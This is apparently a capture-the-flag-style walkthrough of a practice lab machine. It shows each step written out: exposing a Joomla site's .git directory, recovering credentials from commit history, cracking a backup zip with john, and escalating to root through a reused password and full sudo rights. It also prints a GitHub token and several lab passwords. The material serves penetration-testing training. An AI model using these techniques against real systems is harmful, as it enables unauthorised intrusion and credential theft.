## Initial Foothold

Port scan `192.168.150.144`
```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 50:91:30:4c:3d:4e:62:c2:57:76:48:d4:4f:b1:e0:54 (ECDSA)
|_  256 41:ea:b8:bd:56:51:58:f7:62:9d:3a:55:98:1f:f4:25 (ED25519)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
| http-git: 
|   192.168.150.144:80/.git/
|     Git repository found!
|     Repository description: Unnamed repository; edit this file 'description' to name the...
|     Last commit message: Security Update 
|     Remotes:
|_      https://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@github.com/PWK-Challenge-Lab/dev.git
|_http-generator: Nicepage 4.21.12, nicepage.com
| http-methods: 
|_  Supported Methods: HEAD GET POST OPTIONS
|_http-title: Home
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
- 21 (ftp) - ftp anonymous login failed.
- 80 (web) - webpage related to joomla cms. Use joomscan
```
Processing http://192.168.150.144/cms ...

[+] FireWall Detector
[++] Firewall not detected

[+] Detecting Joomla Version
[++] Joomla 4.2.4

[+] Core Joomla Vulnerability
[++] Target Joomla core is not vulnerable

[+] Checking Directory Listing
[++] directory has directory listing : 
http://192.168.150.144/cms/administrator/components
http://192.168.150.144/cms/administrator/modules
http://192.168.150.144/cms/administrator/templates
http://192.168.150.144/cms/images/banners


[+] Checking apache info/status files                                                                                                                       
[++] Readable info/status files are not found                                                                                                               

[+] admin finder                                                                                                                                            
[++] Admin page : http://192.168.150.144/cms/administrator/                                                                                                 

[+] Checking robots.txt existing                                                                                                                            
[++] robots.txt is not found                                                                                                                                

[+] Finding common backup files name                                                                                                                        
[++] Backup files are not found                                                                                                                             

[+] Finding common log files name                                                                                                                           
[++] error log is not found                                                                                                                                 

[+] Checking sensitive config.php.x file                                                                                                                    
[++] Readable config files are not found                                                                                                                    

Your Report : reports/192.168.150.144/                         
```

Use autorecon as feroxbuster is not searching much. The /.git is exposed for this server.
```
200      GET        1l       10w       73c http://192.168.150.144/.git/description
200      GET       11l       29w      306c http://192.168.150.144/.git/config
200      GET        1l        2w       16 http://192.168.150.144/.git/COMMIT_EDITMSG
200      GET        6l       31w     1064c http://192.168.150.144/.git/index
```

We will use git-dumper to extract the git files. Then we check the changes made the the database.php as the current one has no creds.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Crystal]
└─$ git-dumper http://192.168.150.144/.git/ ./crystal-git

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Crystal]
└─$ cd ./crystal-git        # wherever you dumped it
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Crystal]
└─$ git diff-tree -p HEAD

44a055daf7a0cd777f28f444c0d29ddf3ff08c54
diff --git a/configuration/database.php b/configuration/database.php
index 55b1645..8ad08b0 100644
--- a/configuration/database.php
+++ b/configuration/database.php
@@ -2,8 +2,9 @@
 class Database{
     private $host = "localhost";
     private $db_name = "staff";
-    private $username = "stuart@challenge.lab";
-    private $password = "BreakingBad92";
+    private $username = "";
+    private $password = "";
+// Cleartext creds cannot be added to public repos!
     public $conn;
     public function getConnection() {
         $this->conn = null;

```

Login ssh with `stuart:BreakingBad92`.

Alternative:
```
┌──(kali㉿kali)-[~/…/challengelab/OSCPA/Crystal/crystal-git]
└─$ git log -p --all | grep -i -E 'pass|pwd|secret|key|token|user|db'
```

```
**Reading the history (where creds hide):**

- `git log --all --oneline` — every commit on every branch, compact. Always `--all`; secrets love living on a forgotten dev branch.
- `git log -p --all` — full diffs of the entire history in one scroll (pipe to your grep).
- `git show <hash>` — full diff + metadata for one commit.
- `git diff-tree -p <hash>` — just the patch for a commit.
- `git branch -a` and `git tag` — list branches/tags so you know what `--all` is covering.

**Recovering _deleted_ secrets (the part people miss):**

- `git fsck --full` — finds **dangling/unreachable** commits and blobs. When someone committed a password, then "removed" it and the old commit got orphaned, it won't show in `git log` — but fsck finds it.
- `git cat-file -p <hash>` — dumps the raw content of any object (blob/tree/commit) by hash. Pair it with fsck: `git fsck` gives you a dangling blob hash, `git cat-file -p` reads it. Also your fallback when git-dumper leaves you a broken index and `git log` won't run cleanly.
- `git checkout <hash>` or `git checkout <hash> -- <file>` — pull an old version of a file back to read it.

**Intel gathering (usernames + config):**

- `cat .git/config` (or `git config --list`) — remote URLs sometimes carry embedded creds; also shows the repo setup.
- `git log --format='%an %ae'` — author **names and emails**. Those are candidate usernames for SSH/login spraying later — a frequently-overlooked pivot.
```
## Privesc
- `sudo -l` - User may not run sudo
- Check SUID - nothing
- Check capabilities - nothing

Run linpeas to find these files
```
╔══════════╣ Backup folders (T1552.001)
drwxr-xr-x 2 root root 4096 Nov 18  2022 /opt/backup                                                                                                        
-rw-r--r-- 1 stuart stuart 26890 Apr  5  2018 /opt/backup/sitebackup1.zip
-rw-r--r-- 1 stuart stuart 25312 Mar  5  2020 /opt/backup/sitebackup3.zip
-rw-r--r-- 1 stuart stuart 24701 Nov 18  2022 /opt/backup/sitebackup2.zip
```

SCP the files over. 1 and 2 are not archive files while 3 need a password to unzip.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Crystal]
└─$ scp stuart@192.168.150.144:/opt/backup/sitebackup1.zip .
stuart@192.168.150.144's password: 
sitebackup1.zip                                                                                                           100%   26KB 430.7KB/s   00:00    

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Crystal]
└─$ scp stuart@192.168.150.144:/opt/backup/sitebackup2.zip .
stuart@192.168.150.144's password: 
sitebackup2.zip                                                                                                           100%   24KB 141.4KB/s   00:00    

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Crystal]
└─$ scp stuart@192.168.150.144:/opt/backup/sitebackup3.zip .
stuart@192.168.150.144's password: 
sitebackup3.zip                                                   
```

Crack the sitebackup3.zip with john
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Crystal]
└─$ zip2john sitebackup3.zip > sitebackup3.hash
ver 2.0 sitebackup3.zip/joomla/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/administrator/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/api/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/cache/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/cli/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/components/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/images/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/includes/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/language/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/language/overrides/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/layouts/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/libs/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/media/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/modules/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/plugins/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/templates/ is not encrypted, or stored with non-handled compression type
ver 2.0 sitebackup3.zip/joomla/tmp/ is not encrypted, or stored with non-handled compression type

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Crystal]
└─$ john  -w=/usr/share/wordlists/rockyou.txt sitebackup3.hash 
Using default input encoding: UTF-8
Loaded 19 password hashes with 19 different salts (ZIP, WinZip [PBKDF2-SHA1 256/256 AVX2 8x])
Loaded hashes with cost 1 (HMAC size) varying from 28 to 6535
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
codeblue         (sitebackup3.zip/joomla/language/.DS_Store)     
codeblue         (sitebackup3.zip/joomla/includes/app.php)     
codeblue         (sitebackup3.zip/joomla/web.config.txt)     
codeblue         (sitebackup3.zip/joomla/cli/joomla.php)     
codeblue         (sitebackup3.zip/joomla/cli/index.html)     
codeblue         (sitebackup3.zip/joomla/htaccess.txt)     
codeblue         (sitebackup3.zip/joomla/LICENSE.txt)     
codeblue         (sitebackup3.zip/joomla/includes/index.html)     
codeblue         (sitebackup3.zip/joomla/language/overrides/index.html)     
codeblue         (sitebackup3.zip/joomla/cache/index.html)     
codeblue         (sitebackup3.zip/joomla/includes/defines.php)     
codeblue         (sitebackup3.zip/joomla/README.txt)     
codeblue         (sitebackup3.zip/joomla/language/index.html)     
codeblue         (sitebackup3.zip/joomla/.DS_Store)     
codeblue         (sitebackup3.zip/joomla/includes/framework.php)     
codeblue         (sitebackup3.zip/joomla/index.php)     
codeblue         (sitebackup3.zip/joomla/configuration.php)     
codeblue         (sitebackup3.zip/joomla/robots.txt)     
codeblue         (sitebackup3.zip/joomla/tmp/index.html)     
19g 0:00:00:09 DONE (2026-12-03 10:28) 2.036g/s 4390p/s 83412c/s 83412C/s dyesebel..loserface1
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

In configuration.php, we find chloe credentials. `chloe:Ee24zIK4cDhJHL4H`
```
	public $host = 'localhost';
	public $user = 'joomla';
	public $password = 'Password@1';
	public $db = 'jooml';
	public $dbprefix = 'o83rl_';
	public $dbencryption = 0;
	public $dbsslverifyservercert = false;
	public $dbsslkey = '';
	public $dbsslcert = '';
	public $dbsslca = '';
	public $dbsslcipher = '';
	public $force_ssl = 0;
	public $live_site = '';
	public $secret = 'Ee24zIK4cDhJHL4H';
	public $gzip = false;
	public $error_reporting = 'default';
	public $helpurl = 'https://help.joomla.org/proxy?keyref=Help{major}{minor}:{keyref}&lang={langcode}';
	public $offset = 'UTC';
	public $mailonline = true;
	public $mailer = 'mail';
	public $mailfrom = 'chloe@challenge.lab';
	public $fromname = 'Challenge Lab';
	public $sendmail = '/usr/sbin/sendmail';
```

su chloe from stuart account and she has sudo rights on everything. Obtain root.
```
stuart@lab-pwk2-student-cl4-144-ubuntu2204-crystal-249-100:~$ su chloe
Password: 
To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.

chloe@lab-pwk2-student-cl4-144-ubuntu2204-crystal-249-100:/home/stuart$ sudo -l
[sudo] password for chloe: 
Matching Defaults entries for chloe on lab-pwk2-student-cl4-144-ubuntu2204-crystal-249-100:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User chloe may run the following commands on lab-pwk2-student-cl4-144-ubuntu2204-crystal-249-100:
    (ALL : ALL) ALL
chloe@lab-pwk2-student-cl4-144-ubuntu2204-crystal-249-100:/home/stuart$ sudo -i
root@lab-pwk2-student-cl4-144-ubuntu2204-crystal-249-100:~# cd /root

```